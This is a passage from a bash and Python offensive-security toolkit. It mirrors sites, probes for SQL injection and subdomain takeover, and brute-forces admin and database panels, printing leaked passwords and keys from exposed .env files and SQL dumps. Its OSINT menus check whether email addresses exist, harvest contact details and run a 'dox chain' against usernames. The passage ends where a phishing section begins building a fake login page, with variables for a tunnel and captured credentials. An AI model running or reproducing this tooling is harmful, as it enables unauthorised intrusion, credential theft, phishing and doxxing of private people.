        if (mode=="all" or e in EX or any(k in ct for k in ("html","json","javascript","css","xml","text"))) and len(b)<=MAX: save(u,p,e,b)
        if dep<maxd and (any(k in ct for k in ("html","json","javascript","css","xml")) or not ct):
            for l in ext(b.decode("utf-8","ignore")):
                n=urljoin(u,l); pp=urlparse(n)
                if pp.scheme in ("http","https") and pp.netloc.endswith(host):
                    with lk:
                        if n not in seen: q.append((n,dep+1))
    except Exception: pass
def task(u,d):
    try: fetch(u,d)
    finally:
        with lk: ac[0]-=1
if not q:
    q.append((start,0))
    for c in open(common):
        c=c.strip()
        if c: q.append((urljoin(start+"/",c),maxd))
with ThreadPoolExecutor(max_workers=10) as ex:
    while True:
        with lk:
            if pg[0]>=maxp or (ac[0]==0 and not q): break
        while True:
            with lk:
                if not q or ac[0]>=20 or pg[0]>=maxp: break
                u,d=q.popleft(); ac[0]+=1
            ex.submit(task,u,d)
        if time.time()-last[0]>3:
            with lk:
                try: json.dump({"seen":list(seen)[-30000:],"q":[x[0] for x in q],"sv":dict(sv),"ln":ln[-30000:]},open(state,"w"))
                except Exception: pass
            last[0]=time.time()
print(); open(man,"w").writelines(l+"\n" for l in ln)
print(f"  {pg[0]} pages · {sum(sv.values())} files"); print("  "+", ".join(f"{k}×{v}" for k,v in sv.most_common(12)))
zp=os.path.join(os.path.dirname(outdir),f"site_{host.replace(':','_')}.zip")
with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
    for root,_,fs in os.walk(outdir):
        for f in fs:
            fu=os.path.join(root,f); z.write(fu,os.path.relpath(fu,outdir))
    if os.path.exists(man): z.write(man,"MANIFEST.txt")
print(f"  archive: {zp} ({os.path.getsize(zp)//1024} KB)")
PY
  local zp="$DZ/site_${s//[^a-zA-Z0-9]/_}.zip"
  if [ -s "$zp" ]; then ok "$zp"; dz_log grab
    local a; a=$(ask "encrypt? y/N")
    if [ "$a" = y ]; then local pw; read -rsp "  ${C}▸${D} password: " pw; echo
      printf '%s' "$pw" | openssl enc -aes-256-cbc -pbkdf2 -iter 300000 -salt -in "$zp" -out "$zp.enc" -pass stdin
      [ -s "$zp.enc" ] && { rm -f "$zp"; ok "$zp.enc"; }; fi
  else bad "no archive"; fi; pause; }

grab_diff(){ panel "diff two grabs"; ls -1t "$DZR"/*/*.zip 2>/dev/null | head -15 | nl -w2 -s') '
  local a b n; n=$(ask first); a=$(ls -1t "$DZR"/*/*.zip 2>/dev/null | sed -n "${n}p")
  n=$(ask second); b=$(ls -1t "$DZR"/*/*.zip 2>/dev/null | sed -n "${n}p")
  [ -f "$a" ] && [ -f "$b" ] || { bad "bad pick"; pause; return; }
  local ta tb; ta=$(tmpfile); tb=$(tmpfile); mkdir -p "$ta" "$tb"
  unzip -qo "$a" -d "$ta" 2>/dev/null; unzip -qo "$b" -d "$tb" 2>/dev/null
  ( cd "$tb" && find . -type f ) | sort > "$ta.l"; ( cd "$ta" && find . -type f ) | sort > "$tb.l"
  step added; comm -13 "$tb.l" "$ta.l" | head -40 | sed 's/^/  \033[1;32m+\033[0m /'
  step removed; comm -23 "$tb.l" "$ta.l" | head -40 | sed 's/^/  \033[1;31m-\033[0m /'
  step changed
  while read -r f; do cmp -s "$ta/$f" "$tb/$f" || echo "  ${Y}~${D} $f"; done < <(comm -12 "$tb.l" "$ta.l") | head -40
  pause; }

# ================= AUDIT =================
cve_lookup(){ panel "cve lookup"; local s; s=$(ask "xml [$DZ/services.xml]"); s=${s:-$DZ/services.xml}
  [ -f "$s" ] || { bad "no xml"; pause; return; }
  $PY - "$s" > "$DZ/services.txt" <<'PY'
import sys, re
x=open(sys.argv[1],errors="ignore").read()
for m in re.finditer(r'portid="(\d+)".*?name="([^"]+)".*?product="([^"]*)".*?version="([^"]*)"',x,re.S):
    if m.group(4): print(f"{m.group(1)}|{m.group(2)}|{m.group(3)} {m.group(4)}")
PY
  sort -u "$DZ/services.txt" -o "$DZ/services.txt"; [ -s "$DZ/services.txt" ] || { warn none; pause; return; }
  $PY - "$DZ/services.txt" <<'PY'
import sys, re
K=[(r"apache",r"2\.4\.(49|50)","CVE-2021-41773","traversal RCE",9.8),(r"openssh",r"^[1-7]\.","CVE-2018-15473","user enum",5.3),
   (r"vsftpd",r"2\.3\.4","backdoor","smiley",10.0),(r"samba",r"3\.[0-5]","CVE-2017-7494","SambaCry",9.8),
   (r"log4j",r"","CVE-2021-44228","Log4Shell",10.0),(r"jenkins",r"","CVE-2024-23897","file read",9.8)]
for l in open(sys.argv[1]):
    p,sv,v=l.strip().split("|")
    for a,b,c,d,s in K:
        if re.search(a,v,re.I) and (not b or re.search(b,v)): print(f"\033[1;31m  [{s}] {p}/{sv} {v} → {c} ({d})\033[0m")
PY
  pause; }

tls_audit(){ panel "tls / headers"; local h; h=$(ask host); [ -z "$h" ] && return; dz_init "$h"
  $PY - "$h" <<'PY' | tee "$DZ/audit.txt"
import sys, ssl, socket, requests
requests.packages.urllib3.disable_warnings()
h=sys.argv[1]; n=0
try:
    r=requests.get(f"https://{h}",headers={"User-Agent":"Mozilla/5.0"},timeout=12,verify=False)
    hd={k.lower():v for k,v in r.headers.items()}
    for k,m in [("strict-transport-security","HSTS missing"),("content-security-policy","CSP missing"),
                ("x-frame-options","clickjacking"),("x-content-type-options","MIME sniff"),("referrer-policy","referrer leak")]:
        if k not in hd: print(f"  [\033[1;33mmed\033[0m] {m}"); n+=1
    c=r.headers.get("set-cookie","")
    for f,m in (("secure","no Secure"),("httponly","no HttpOnly"),("samesite","no SameSite")):
        if c and f not in c.lower(): print(f"  [\033[1;33mmed\033[0m] cookie {m}"); n+=1
    if requests.get(f"http://{h}",timeout=10,allow_redirects=False).status_code not in (301,302,308):
        print("  [\033[1;33mmed\033[0m] no https redirect"); n+=1
except Exception as e: print(f"  [!] {str(e)[:60]}")
try:
    ctx=ssl.create_default_context()
    with socket.create_connection((h,443),timeout=8) as s:
        with ctx.wrap_socket(s,server_hostname=h) as ss: print(f"  [info] cert expires {ss.getpeercert().get('notAfter')}")
except ssl.SSLCertVerificationError as e: print(f"  [\033[1;31mhigh\033[0m] invalid cert {e.verify_message}"); n+=1
except Exception: pass
print(f"\n  {n} issue(s)")
PY
  pause; }

wayback(){ panel "wayback harvest"; local d; d=$(ask domain); [ -z "$d" ] && return; dz_init "$d"
  CURL -s "http://web.archive.org/cdx/search/cdx?url=*.$d&output=text&fl=original&collapse=urlkey&limit=5000" \
    | sed 's#^https\?://##' | sort -u > "$DZ/ep.raw"
  grep -iE 'admin|login|backup|\.sql|\.env|\.git|config|api/|upload|dump|\.bak|\.zip|phpmyadmin|adminer|debug' "$DZ/ep.raw" | sort -u > "$DZ/endpoints.txt"
  ok "$(wc -l < "$DZ/endpoints.txt")"; head -30 "$DZ/endpoints.txt"; pause; }

sqli(){ panel "sqli detect"; local s; s=$(ask "list [$DZ/endpoints.txt]"); s=${s:-$DZ/endpoints.txt}
  [ -f "$s" ] || { bad "no list"; pause; return; }
  grep -E '=' "$s" | sed 's#^#https://#; s#https://https#https#' | sort -u > "$DZ/sq.txt"
  $PY - "$DZ/sq.txt" <<'PY'
import sys, requests, urllib.parse
requests.packages.urllib3.disable_warnings()
E=[b"SQL syntax",b"mysql_fetch",b"ORA-0",b"PostgreSQL",b"unclosed quotation",b"SQLSTATE"]
for u in [l.strip() for l in open(sys.argv[1])][:50]:
    p=urllib.parse.urlparse(u); q=urllib.parse.parse_qs(p.query,keep_blank_values=True)
    for k in q:
        def b(v):
            d={x:y[0] for x,y in q.items()}; d[k]=v; return p._replace(query=urllib.parse.urlencode(d)).geturl()
        try:
            if any(e in requests.get(b(q[k][0]+"'"),timeout=12,verify=False).content for e in E):
                print(f"\033[1;31m  [ERROR]\033[0m {k}\n     {u}")
        except Exception: pass
PY
  pause; }

takeover(){ panel "subdomain takeover"; local d; d=$(ask domain); [ -z "$d" ] && return; dz_init "$d"
  CURL -s "https://crt.sh/?q=%25.$d&output=json" | jq -r '.[].name_value' 2>/dev/null | sed 's/\*\.//' | sort -u > "$DZ/subs.txt"
  $PY - "$DZ/subs.txt" <<'PY'
import sys, subprocess, requests
F={"github.io":(b"There isn't a GitHub Pages site here","GitHub"),"herokuapp.com":(b"No such app","Heroku"),
   "s3.amazonaws.com":(b"NoSuchBucket","S3"),"netlify.app":(b"Not Found - Request ID","Netlify"),
   "azurewebsites.net":(b"404 Web Site not found","Azure"),"bitbucket.io":(b"Repository not found","Bitbucket")}
for s in [l.strip() for l in open(sys.argv[1])][:100]:
    c=subprocess.run(["dig","+short","CNAME",s],capture_output=True,text=True).stdout.strip()
    for k,(sig,nm) in F.items():
        if k in c:
            try:
                if sig in requests.get(f"http://{s}",timeout=10,verify=False).content: print(f"\033[1;31m  [VULN]\033[0m {s} → {c} ({nm})")
                else: print(f"\033[1;33m  [dangling]\033[0m {s} → {c}")
            except Exception: print(f"\033[1;33m  [dangling]\033[0m {s} → {c}")
            break
PY
  pause; }

dz_report(){ panel report
  local p; p=$(ls -1t "$DZR" 2>/dev/null | head -12 | nl -w2 -s') '); [ -z "$p" ] && { warn none; pause; return; }
  echo "$p"; local n; n=$(ask pick); DZ="$DZR/$(ls -1t "$DZR" | sed -n "${n}p")"
  echo -e "  ${M}1${D} markdown   ${M}2${D} html"; local f; read -rp "  ${C}▸${D} format: " f
  if [ "$f" = 2 ]; then
    local r="$DZ/report.html" img=""
    if have chromium || have chromium-browser || have google-chrome || have wkhtmltoimage; then
      local host; host=$(sed -n '1s/^# //p' "$DZ/target.md"); [ -n "$host" ] && shot "https://$host" "$DZ/shot.png" && img="$DZ/shot.png"
    fi
    { echo '<!DOCTYPE html><meta charset="utf-8"><title>TR4GIX report</title><style>'
      echo 'body{background:#0d1117;color:#c9d1d9;font-family:monospace;padding:24px}h1{color:#ff2e88}'
      echo 'h2{color:#39d0d8;border-bottom:1px solid #30363d}pre{background:#161b22;padding:12px;border-radius:6px;overflow:auto;font-size:12px}'
      echo 'img{max-width:100%;border:1px solid #30363d}</style><h1>TR4GIX report</h1>'
      sed 's/^# //' "$DZ/target.md" | sed 's/^/<p>/; s/$/<\/p>/'; echo "<p>$(date)</p>"
      [ -n "$img" ] && echo "<h2>screenshot</h2><img src=\"data:image/png;base64,$(base64 -w0 "$img")\">"
    } > "$r"
    local s2
    for s2 in recon.txt services.txt panels.txt audit.txt takeover.txt sqli.txt endpoints.txt hits.txt notes.md; do
      [ -s "$DZ/$s2" ] && { echo "<details open><summary><h2>$s2</h2></summary><pre>" >> "$r"
        sed 's/\x1b\[[0-9;]*m//g; s/</\&lt;/g' "$DZ/$s2" >> "$r"; echo "</pre></details>" >> "$r"; }
    done
    ok "$r"; local a; a=$(ask "open? y/N"); [ "$a" = y ] && open_url "$r"
  else
    local r="$DZ/REPORT.md"; { echo "# Report"; sed 's/^# //' "$DZ/target.md"; date; } > "$r"
    local s2
    for s2 in recon.txt services.txt panels.txt audit.txt takeover.txt sqli.txt endpoints.txt hits.txt notes.md; do
      [ -s "$DZ/$s2" ] && { echo; echo "## $s2"; sed 's/\x1b\[[0-9;]*m//g' "$DZ/$s2"; } >> "$r"
    done
    ok "$r"
  fi
  pause; }

menu_audit(){ while :; do panel audit; cat <<EOF
$(item 1 "tls / headers")      $(item 4 "sqli detect")
$(item 2 "cve from recon")     $(item 5 "subdomain takeover")
$(item 3 "wayback harvest")    $(item 6 "report md/html")
EOF
back; prompt; read -r c
case $c in 1)tls_audit;;2)cve_lookup;;3)wayback;;4)sqli;;5)takeover;;6)dz_report;;0)break;;esac; done; }

# ================= ADMIN / DB =================
seed_adpaths(){ [ -s "$WL/adpaths.txt" ] && return
  printf '%s\n' admin adminpanel administrator administration manage manager controlpanel cpanel \
    webadmin admincp login login.php signin auth panel dashboard backend backoffice wp-admin \
    wp-login.php joomla/administrator phpmyadmin pma myadmin mysql adminer adminer.php db \
    dbadmin database databases sql sqladmin phppgadmin pgadmin mongo-express redis-commander \
    kibana grafana prometheus elasticsearch phpinfo.php server-status webmin plesk whm \
    directadmin cockpit portainer jenkins nagios zabbix netdata config.php .env .git/config \
    backup db.sql dump.sql swagger api-docs graphql > "$WL/adpaths.txt"
  local i; for i in $(seq 1 200); do printf 'admin%s\nadmin%s/\nadmin%s.php\nadmin_%s\n' $i $i $i $i; done >> "$WL/adpaths.txt"
  sort -u "$WL/adpaths.txt" -o "$WL/adpaths.txt"; }

write_adscan(){ cat > "$PH/adscan.py" <<'PY'
import sys, re, hashlib, time, random, requests, concurrent.futures as cf
requests.packages.urllib3.disable_warnings()
SIG=[("phpMyAdmin",[b"phpMyAdmin"]),("Adminer",[b"adminer"]),("WordPress",[b"wp-login",b"wp-admin"]),
 ("cPanel",[b"cPanel"]),("Plesk",[b"Plesk"]),("Webmin",[b"Webmin"]),("Jenkins",[b"Jenkins"]),
 ("Grafana",[b"Grafana"]),("Kibana",[b"kibana"]),("Portainer",[b"Portainer"]),("Joomla",[b"Joomla"]),
 ("Drupal",[b"Drupal"]),("phpinfo",[b"phpinfo()"]),("ENV LEAK",[b"DB_PASSWORD",b"APP_KEY"]),
 ("listing",[b"Index of /"]),("SQL DUMP",[b"INSERT INTO"]),("git config",[b"repositoryformatversion"]),
 ("DB error",[b"SQLSTATE",b"mysql_fetch"])]
L={"ENV LEAK","SQL DUMP","git config"}
def nm(b): return hashlib.md5(re.sub(rb"\s+",b" ",b.lower())[:5000]).hexdigest()
base=sys.argv[2] if len(sys.argv)>2 else None
delay=int(sys.argv[3]) if len(sys.argv)>3 else 0
SOFT=None
if base:
    try:
        g=requests.get(base.rstrip("/")+"/zzq-9143",headers={"User-Agent":"Mozilla/5.0"},timeout=8,verify=False)
        if g.status_code==200 and len(g.content)>200: SOFT=(len(g.content),nm(g.content))
    except Exception: pass
def probe(u):
    try:
        if delay: time.sleep(random.uniform(delay/1000,delay*2/1000))
        r=requests.get(u,headers={"User-Agent":"Mozilla/5.0 Chrome/120"},timeout=9,verify=False,allow_redirects=False,stream=True)
        c=r.status_code; loc=r.headers.get("Location","")
        if c in (301,302,303,307,308) and loc: r.close(); return ("R",u,loc[:60])
        if c in (401,403): r.close(); return ("L",u,f"HTTP {c}")
        if c!=200: r.close(); return (None,u,"")
        b=r.raw.read(120000); r.close()
        if SOFT and abs(len(b)-SOFT[0])<max(80,SOFT[0]*0.05) and nm(b)==SOFT[1]: return ("S",u,"")
        for n,s in SIG:
            if any(x in b for x in s):
                ex=""
                if n in L:
                    m=re.findall(rb"(?:DB_|APP_|password)\w*\s*[=:]\s*\S+",b)
                    if m: ex=b" ".join(m[:3]).decode("utf-8","ignore")[:100]
                return ("F",u,n+("  →  "+ex if ex else ""))
        return (None,u,"")
    except Exception: return (None,u,"")
urls=list(dict.fromkeys(l.strip() for l in open(sys.argv[1]) if l.strip()))[:500]
h=s=0; w=20 if not delay else max(3,int(20/max(delay,1)*4))
with cf.ThreadPoolExecutor(max_workers=w) as ex:
    for res,u,i in ex.map(probe,urls):
        if res=="F": print(f"\033[1;32m  [FOUND]\033[0m  {i}\n           {u}"); h+=1
        elif res=="L": print(f"\033[1;35m  [locked]\033[0m {i}  {u}")
        elif res=="R": print(f"\033[1;33m  [redir]\033[0m  {u} → {i}")
        elif res=="S": s+=1
print(f"\n  {h} confirmed · {s} soft-404 · {len(urls)} probed")
PY
}

ad_ports(){ $PY - "$1" <<'PY'
import socket, sys, concurrent.futures as cf
P={3306:"MySQL",5432:"PostgreSQL",27017:"MongoDB",6379:"Redis",9200:"Elasticsearch",5984:"CouchDB",1433:"MSSQL",7474:"Neo4j"}
def t(p):
    s=socket.socket(); s.settimeout(3)
    try: s.connect((sys.argv[1],p)); s.close(); return p
    except Exception: return None
f=0
with cf.ThreadPoolExecutor(max_workers=10) as ex:
    for r in ex.map(t,P):
        if r: print(f"\033[1;32m  [OPEN]\033[0m {r}/{P[r]}"); f+=1
print(f"  {f} db port(s)" if f else "  no db ports")
PY
}

ad_find(){ panel "admin / database finder"; local s; s=$(ask site); [ -z "$s" ] && return
  s=$(printf '%s' "$s" | sed -E 's#^https?://##; s#/.*$##'); owner_match "$s" && owner_screen
  scope_check "$s" || return; seed_adpaths; write_adscan; dz_init "$s"
  local base="https://$s"; CURL -s -o /dev/null -m 8 "$base" || base="http://$s"
  info "$base · $(wc -l < "$WL/adpaths.txt") paths"
  local u="$DZ/paths.txt"; : > "$u"
  while read -r p; do [ -n "$p" ] && echo "$base/$p" >> "$u"; done < "$WL/adpaths.txt"
  step paths; $PY "$PH/adscan.py" "$u" "$base" "$DELAY" | tee "$DZ/panels.txt"
  step "db ports"; ad_ports "$s" | tee -a "$DZ/panels.txt"
  step dorks; : > "$DZ/dork.txt"
  for d in "site:$s inurl:admin" "site:$s intitle:admin" "site:$s inurl:login" "site:$s ext:sql" "site:$s ext:env"; do
    CURL -s -A "$(ua)" --data-urlencode "q=$d" "https://html.duckduckgo.com/html/" | grep -oP 'uddg=\K[^"&]+' \
      | $PY -c "import sys,urllib.parse;[print(urllib.parse.unquote(l.strip())) for l in sys.stdin]" | grep -i "$s" >> "$DZ/dork.txt"; sleep 2; done
  [ -s "$DZ/dork.txt" ] && $PY "$PH/adscan.py" "$DZ/dork.txt" "$base" "$DELAY" | tee -a "$DZ/panels.txt"
  ok "dossier $DZ"; notify "admin finder done"; pause; }

# ================= OSINT =================
SITE_TPL=("https://github.com/%s" "https://gitlab.com/%s" "https://codeberg.org/%s" "https://www.reddit.com/user/%s"
"https://twitter.com/%s" "https://x.com/%s" "https://www.instagram.com/%s/" "https://www.tiktok.com/@%s"
"https://keybase.io/%s" "https://about.me/%s" "https://linktr.ee/%s" "https://www.patreon.com/%s"
"https://www.youtube.com/@%s" "https://soundcloud.com/%s" "https://steamcommunity.com/id/%s"
"https://www.chess.com/member/%s" "https://leetcode.com/%s" "https://www.kaggle.com/%s"
"https://www.behance.net/%s" "https://dribbble.com/%s" "https://unsplash.com/@%s" "https://letterboxd.com/%s"
"https://www.last.fm/user/%s" "https://t.me/%s" "https://vk.com/%s")

o_user(){ panel "username enum"; local u; u=$(ask username); owner_match "$u" && owner_screen
  printf '%s\n' "${SITE_TPL[@]}" | xargs -P 16 -I{} bash -c '
    c=$(curl -s -o /dev/null -w "%{http_code}" -L -m 10 -A "Mozilla/5.0" "${1//%s/$2}")
    [ "$c" = 200 ] && printf "  \033[1;32m[+]\033[0m %s\n" "${1//%s/$2}"' _ {} "$u" | sort | tee "$LOOT/user_$u.txt"
  echo; ok "$(wc -l < "$LOOT/user_$u.txt") hit(s)"
  local a; a=$(ask "MORE DETAILS? y/N"); [ "$a" = y ] && o_more "$u" "$LOOT/user_$u.txt"; pause; }

o_more(){ local u=$1 f=$2; step "details $u"
  echo -e "  ${M}┌──────────────────┬────────────────────┬────────────┬────────┐${D}"
  echo -e "  ${M}│${W} platform         │ display name       │ joined     │ stats  ${M}│${D}"
  echo -e "  ${M}├──────────────────┼────────────────────┼────────────┼────────┤${D}"
  local l pl d
  while read -r l; do pl=$(printf '%s' "$l" | sed -E 's#.*\[.\]. ##; s#https?://##; s#/.*##')
    case "$l" in
      *github*) d=$(CURL -s "https://api.github.com/users/$u")
        printf "  ${M}│${D} %-16.16s ${M}│${D} %-18.18s ${M}│${D} %-10.10s ${M}│${D} %-6.6s ${M}│${D}\n" "$pl" "$(echo "$d"|jq -r '.name // "-"')" "$(echo "$d"|jq -r '.created_at // "-"'|cut -c1-10)" "r:$(echo "$d"|jq -r '.public_repos // 0')";;
      *reddit*) d=$(CURL -s -A "$(ua)" "https://www.reddit.com/user/$u/about.json")
        printf "  ${M}│${D} %-16.16s ${M}│${D} %-18.18s ${M}│${D} %-10.10s ${M}│${D} %-6.6s ${M}│${D}\n" "$pl" "$(echo "$d"|jq -r '.data.name // "-"')" "-" "k:$(echo "$d"|jq -r '.data.total_karma // 0')";;
      *) printf "  ${M}│${D} %-16.16s ${M}│${D} %-18.18s ${M}│${D} %-10.10s ${M}│${D} %-6.6s ${M}│${D}\n" "$pl" "-" "-" "-";;
    esac; done < "$f"
  echo -e "  ${M}└──────────────────┴────────────────────┴────────────┴────────┘${D}"; dz_log "details $u"; }

o_github(){ panel "github profile"; local u; u=$(ask username)
  CURL -s "https://api.github.com/users/$u" | jq -r 'if .login then "  name: \(.name // "-")\n  bio: \(.bio // "-")\n  location: \(.location // "-")\n  repos: \(.public_repos)\n  joined: \(.created_at)" else "  not found" end' 2>/dev/null; pause; }

o_email(){ panel "email osint"; need dig || { pause; return; }
  local e; e=$(ask email); [ -z "$e" ] && return; owner_match "${e%%@*}" && owner_screen
  local g; g=$(printf '%s' "$e" | md5sum | cut -d' ' -f1)
  step mx; dig +short MX "${e#*@}"
  step google; CURL -s -D - -o /dev/null -A "$(ua)" "https://mail.google.com/mail/gxlu?email=$(printf '%s' "$e" | sed 's/@/%40/')" | grep -qi COMPASS= \
    && ok "gmail exists" || bad "no mailbox"
  step gravatar; CURL -s "https://gravatar.com/$g.json" | jq -r '"  name: \(.entry[0].displayName // "-")"' 2>/dev/null || info none
  step footprint
  info "calendar https://calendar.google.com/calendar/embed?src=$e"
  info "maps     https://www.google.com/maps/contrib/search/$e"; pause; }

o_phone(){ panel "phone osint"; local n; n=$(ask "number (+cc)"); [ -z "$n" ] && return
  $PY - "$n" <<'PY'
import sys
try:
    import phonenumbers as p
    from phonenumbers import geocoder, carrier
    x=p.parse(sys.argv[1],None)
    print(f"  valid {p.is_valid_number(x)} · {carrier.name_for_number(x,'en') or '?'} · {geocoder.description_for_number(x,'en') or '?'}")
except ImportError: print("  pip install phonenumbers")
PY
  pause; }
o_telegram(){ panel telegram; local u; u=$(ask username); u=${u#@}
  CURL -s -A "$(ua)" "https://t.me/$u" | grep -q tgme_page_title && ok exists || bad free; pause; }
o_tiktok(){ panel "tiktok check"; local u; u=$(ask username); u=${u#@}
  c=$(CURL -s -o /dev/null -w '%{http_code}' -A "$(ua)" "https://www.tiktok.com/@$u")
  [ "$c" = 200 ] && ok exists || bad "free ($c)"; pause; }
o_insta_chk(){ panel "instagram check"; local u; u=$(ask username); u=${u#@}
  CURL -s -A "$(ua)" "https://www.instagram.com/$u/" | grep -q 'og:description' && ok exists || bad free; pause; }
o_whois(){ panel whois; local d; d=$(ask domain); whois "$d" 2>/dev/null; pause; }
o_dns(){ panel dns; local d; d=$(ask domain); for t in A AAAA MX NS TXT; do step "$t"; dig +short "$t" "$d"; done; pause; }
o_subs(){ panel subdomains; local d; d=$(ask domain)
  CURL -s "https://crt.sh/?q=%25.$d&output=json" | jq -r '.[].name_value' 2>/dev/null | sed 's/\*\.//' | sort -u | tee "$LOOT/subs_$d.txt" | head -50; pause; }
o_subbrute(){ panel "subdomain brute"; local d wl; d=$(ask domain); wl=$(ask "wordlist [$WL/subdomains.txt]"); wl=${wl:-$WL/subdomains.txt}
  [ -f "$wl" ] || { printf '%s\n' www mail ftp dev test staging admin api blog shop cdn app portal vpn git \
    jenkins ci demo beta old new backup db mysql phpmyadmin webmail smtp pop imap ns1 ns2 > "$WL/subdomains.txt"; wl="$WL/subdomains.txt"; }
  while read -r s; do [ -z "$s" ] && continue
    if dig +short "$s.$d" | grep -q .; then ok "$s.$d → $(dig +short "$s.$d" | head -1)"; fi
  done < "$wl"; pause; }
o_san(){ panel "cert SAN"; local d; d=$(ask domain)
  echo | openssl s_client -connect "$d:443" -servername "$d" 2>/dev/null | openssl x509 -noout -ext subjectAltName 2>/dev/null \
    | tr ',' '\n' | grep -oP 'DNS:\K[^ ]+' | sort -u | tee "$LOOT/san_$d.txt"; pause; }
o_ip(){ panel "ip intel"; local i; i=$(ask ip); CURL -s "http://ip-api.com/line/$i?fields=status,country,city,isp,org,as,query"; pause; }
o_mac(){ panel "mac lookup"; local m; m=$(ask mac); CURL -s "https://api.macvendors.com/$m"; echo; pause; }
o_fav(){ panel "favicon hash"; local u; u=$(ask url)
  $PY - "$u" <<'PY'
import sys, base64, hashlib, requests
try:
    b=requests.get(sys.argv[1].rstrip("/")+"/favicon.ico",timeout=12,verify=False).content
    e=base64.encodebytes(b); print("  md5 :",hashlib.md5(e).hexdigest())
    try:
        import mmh3; print("  mmh3:",mmh3.hash(e))
    except ImportError: print("  pip install mmh3")
except Exception as ex: print("  err",ex)
PY
  pause; }
o_emails(){ panel "email harvest"; local u; u=$(ask url)
  CURL -s -A "$(ua)" "$u" | grep -oP '[\w.+-]+@[\w-]+\.[\w.]+' | sort -u | head -40; pause; }
o_clue(){ panel "clue finder"; local u; u=$(ask username)
  printf '%s\n' "${SITE_TPL[@]}" | head -12 | xargs -P 8 -I{} bash -c '
    b=$(curl -s -L -m 10 -A "Mozilla/5.0" "${1//%s/$2}")
    echo "$b" | grep -oP "[\w.+-]+@[\w-]+\.[\w.]+|\+?[0-9]{9,15}" | head -3 | sed "s#^#  ${1//%s/$2} → #"' _ {} "$u" | sort -u | head -30
  pause; }
o_shodan(){ panel shodan; local k; k=$(cat "$BASE/.shodan_key")
  [ -z "$k" ] && { k=$(ask "api key"); [ -z "$k" ] && return; printf '%s' "$k" > "$BASE/.shodan_key"; }
  local q; q=$(ask query); CURL -s "https://api.shodan.io/shodan/host/search?key=$k&query=$(printf '%s' "$q" | sed 's/ /%20/g')" | jq -r '.matches[]? | "  \(.ip_str):\(.port)"' | head -30; pause; }
tor_find(){ panel "tor finder"; local q; q=$(ask topic); [ -z "$q" ] && return
  $PY - "$q" <<'PY'
import sys, re, requests
from urllib.parse import quote
f={}
for u in (f"https://ahmia.fi/search/?q={quote(sys.argv[1])}", f"https://onionsearchengine.com/search.php?search={quote(sys.argv[1])}&d=0"):
    try:
        for m in re.finditer(r'href="https?://([a-z2-7]{16,56}\.onion[^"]*)"[^>]*>([^<]{0,80})', requests.get(u,timeout=25).text, re.I):
            f.setdefault(m.group(1),m.group(2).strip())
    except Exception: pass
print(f"  {len(f)} onion(s)")
for a,t in f.items(): print(f"  http://{a}   {t}")
PY
  pause; }
dox(){ panel "dox chain"; local u; u=$(ask username); owner_match "$u" && owner_screen; dz_init "$u"
  step "1/3 profiles"; o_user; step "2/3 clues"; o_clue
  step "3/3"; wc -l < "$LOOT/user_$u.txt" 2>/dev/null | xargs -I{} ok "{} profile(s) · $DZ"; dz_log "dox $u"; pause; }
menu_osint(){ while :; do panel osint; cat <<EOF
$(item 1 "username enum")     $(item 8 "whois")
$(item 2 "email + google")    $(item 9 "dns")
$(item 3 "phone")             $(item 10 "subdomains crt")
$(item 4 "telegram")          $(item 11 "subdomain brute")
$(item 5 "tiktok")            $(item 12 "cert SAN")
$(item 6 "instagram")         $(item 13 "ip intel")
$(item 7 "github")            $(item 14 "mac lookup")
$(item 15 "favicon hash")     $(item 16 "email harvest")
$(item 17 "clue finder")      $(item 18 "dox chain")
$(item 19 "shodan")           $(item 20 "tor finder")
$(item 21 "dork builder")
EOF
back; prompt; read -r c
case $c in 1)o_user;;2)o_email;;3)o_phone;;4)o_telegram;;5)o_tiktok;;6)o_insta_chk;;7)o_github;;
 8)o_whois;;9)o_dns;;10)o_subs;;11)o_subbrute;;12)o_san;;13)o_ip;;14)o_mac;;15)o_fav;;16)o_emails;;
 17)o_clue;;18)dox;;19)o_shodan;;20)tor_find;;21)menu_dork;;0)break;;esac; done; }

# ================= DORK =================
DQ=()
dork_add(){ panel "add clause"; echo " 1 site: 2 inurl: 3 intitle: 4 intext: 5 filetype: 6 ext: 7 \"phrase\" 8 -exclude 9 before: 10 after: 11 raw"
  read -rp "  ${C}▸${D} op: " o; local v
  case $o in 1)v=$(ask d);DQ+=("site:$v");;2)v=$(ask f);DQ+=("inurl:$v");;3)v=$(ask t);DQ+=("intitle:\"$v\"");;
   4)v=$(ask t);DQ+=("intext:\"$v\"");;5)v=$(ask e);DQ+=("filetype:$v");;6)v=$(ask e);DQ+=("ext:$v");;
   7)v=$(ask p);DQ+=("\"$v\"");;8)v=$(ask t);DQ+=("-$v");;9)v=$(ask d);DQ+=("before:$v");;10)v=$(ask d);DQ+=("after:$v");;
   11)v=$(ask r);DQ+=("$v");; esac; }
dork_run(){ [ ${#DQ[@]} -eq 0 ] && { pause; return; }
  local q="${DQ[*]}" e; e=$($PY -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$q")
  panel dork; echo -e "  ${W}$q${D}\n"; info "ddg    https://duckduckgo.com/?q=$e"; info "google https://www.google.com/search?q=$e"
  echo "$q" >> "$LOOT/dorks.txt"; local a; a=$(ask "open? ddg/goog/no")
  [ "$a" = ddg ] && open_url "https://duckduckgo.com/?q=$e"; [ "$a" = goog ] && open_url "https://www.google.com/search?q=$e"; pause; }
menu_dork(){ while :; do panel "dork builder"; echo -e "  current: ${W}${DQ[*]:-(empty)}${D}"
  echo " 1 add 2 show 3 run 4 drop 5 clear 0 back"; prompt; read -r c
  case $c in 1)dork_add;;2)panel cur; echo "  ${DQ[*]}"; pause;;3)dork_run;;4)unset 'DQ[-1]';DQ=("${DQ[@]}");;5)DQ=();;0)break;;esac; done; }

# ================= PHISHING =================
PH_PID=""; PH_TUN=""; PH_CREDS=""
phish_tpl(){ local b=$1 c=$2 f=$3
cat > "$f" <<HTML
<!DOCTYPE html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>$b</title><style>*{box-sizing:border-box}body{margin:0;height:100vh;display:flex;align-items:center;justify-content:center;background:#f2f3f5;font-family:-apple-system,Segoe UI,Roboto,sans-serif}
.c{background:#fff;padding:38px;border-radius:12px;width:360px;box-shadow:0 8px 30px rgba(0,0,0,.12);text-align:center}
h2{margin:0 0 6px}p{font-size:13px;color:#666;margin:0 0 22px}
input{width:100%;padding:12px;margin:0 0 12px;border:1px solid #d6d9dd;border-radius:7px;background:#fafbfc}
